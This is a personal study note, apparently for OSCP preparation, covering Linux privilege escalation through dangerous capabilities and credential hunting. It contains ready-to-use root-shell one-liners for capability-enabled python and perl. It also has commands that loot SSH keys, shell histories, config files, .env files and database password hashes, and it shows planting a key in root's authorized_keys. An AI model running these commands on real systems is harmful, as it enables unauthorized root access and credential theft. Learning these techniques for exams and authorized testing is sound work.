---
tags: [oscp, privesc, linux, credentials, capabilities]
aliases: [Linux Capabilities, getcap, Linux Credential Hunting, SSH keys]
---

# :LiKey: Linux Credentials & Capabilities

Back to [[00 - Linux PrivEsc MOC]]

Two paths here: a **capability** that grants root directly, or a **credential** you loot and reuse.

## :LiDna: Capabilities

Capabilities grant slices of root power to a binary without full SUID. A dangerous one = root.
```bash
getcap -r / 2>/dev/null
```
### Dangerous capabilities & exploits
| Capability on binary | Exploit |
|----------------------|---------|
| `cap_setuid+ep` on python | `python -c 'import os;os.setuid(0);os.system("/bin/bash")'` |
| `cap_setuid+ep` on perl | `perl -e 'use POSIX;setuid(0);exec "/bin/bash";'` |
| `cap_setuid` on ruby/node | set uid 0 then spawn shell |
| `cap_dac_read_search` | read any file (e.g., `/etc/shadow`) |
| `cap_dac_override` | write any file |
| `cap_sys_admin` | broad — often full compromise |

```bash
:: Example: python3.8 has cap_setuid+ep
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
> [!tip] Check GTFOBins "Capabilities" section for the exact payload per binary.

## :LiSearch: Credential hunting

### Shell history
```bash
cat ~/.bash_history

cat ~/.zsh_history ~/.mysql_history ~/.*_history 2>/dev/null

:: other users (if readable)
cat /home/*/.bash_history 2>/dev/null
```

### SSH keys
```bash
ls -la ~/.ssh/

find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null

find / -name "authorized_keys" 2>/dev/null

cat ~/.ssh/id_rsa
```
- Private key found → `chmod 600 id_rsa; ssh -i id_rsa user@host`.
- Encrypted key → crack it → [[00 - Password Attacks MOC|Password Attacks]] (`ssh2john`).
- **Writable `authorized_keys`** for root → add your own public key → SSH in as root.
```bash
:: add your key to a target user's authorized_keys
:: if writable
echo "<your_pubkey>" >> /root/.ssh/authorized_keys
```

### Config files & web app creds
```bash
grep -riE "password|passwd|secret|api[_-]?key|token" /var/www 2>/dev/null

:: WordPress DB creds
cat /var/www/html/wp-config.php 2>/dev/null

cat /var/www/html/config.php 2>/dev/null

find / -name "*.env" 2>/dev/null -exec cat {} \;

:: Django SECRET/DB
find / -name "settings.py" 2>/dev/null

cat /etc/apache2/.htpasswd 2>/dev/null
```
> [!tip] DB password frequently == a system user's password. Pull DB creds, then `su <user>` / SSH with them.

### Database credentials → dump & reuse
```bash
mysql -u root -p<pass> -e "SELECT user,password FROM mysql.user;"

:: App DBs often store user password hashes → crack → reuse
```

### In-memory / env
```bash
env

cat /proc/self/environ 2>/dev/null

:: Sometimes creds passed as process args:
ps aux | grep -i pass
```

## :LiRepeat: Reuse & su

> [!abstract] Found a password? Try it everywhere.
> ```bash
> :: does the found pass work for root?
> su root
>
> su <otheruser>
>
> :: re-check sudo as the new user
> sudo -l
>
> :: reuse across services
> ssh user@localhost
> ```
> Password reuse (DB pass → system user, user A → root) is one of the most common exam escalations.

### Mail & misc stashes
```bash
cat /var/mail/* /var/spool/mail/* 2>/dev/null

ls -la /opt /srv /tmp /var/backups

:: sometimes /etc/shadow.bak!
cat /var/backups/* 2>/dev/null
```

> [!tip] `/var/backups/` and `/opt/` often hold backups of `/etc/shadow`, config files, or scripts with hard-coded creds.

Next → [[06 - Kernel NFS Docker and Misc]] for group/kernel paths, or condense everything in [[99 - Linux PrivEsc Playbook]].

## :LiTriangleAlert: Common errors & fixes

> [!bug] Capability payload doesn't give root
> - The binary must have `cap_setuid` (and often `+ep`). `cap_dac_read_search` only **reads** files; it won't spawn a root shell — use it to read `/etc/shadow` instead.
> - Call the **exact** binary that holds the cap (e.g. `/usr/bin/python3.8`, not `python3`). Symlinks may not carry the cap.

> [!bug] SSH key: `UNPROTECTED PRIVATE KEY FILE` / `bad permissions`
> `chmod 600 id_rsa` before use. SSH refuses world-readable keys.

> [!bug] SSH key is encrypted (asks for a passphrase you don't have)
> Crack it: `ssh2john id_rsa > h; john --wordlist=rockyou.txt h` → [[00 - Password Attacks MOC|Password Attacks]].

> [!bug] Added your key to `authorized_keys` but still can't log in
> - File/dir perms: `~/.ssh` must be `700`, `authorized_keys` `600`, owned by that user.
> - `PubkeyAuthentication` may be disabled, or the account's shell is `/usr/sbin/nologin`.
> - Wrong user's `authorized_keys` — target the one whose shell you want.

> [!bug] Found a password but `su root` / `su user` fails
> - You need a **TTY**: upgrade the shell (`python3 -c 'import pty;pty.spawn("/bin/bash")'`) or `su` silently fails.
> - The password may belong to a **service/DB**, not a system user — try it on the DB, or on other usernames (reuse), and via SSH.

> [!bug] Creds in a config but which user?
> Try the DB password as every local user's password (`cat /etc/passwd` for names with real shells), and against SSH. Reuse is the point.
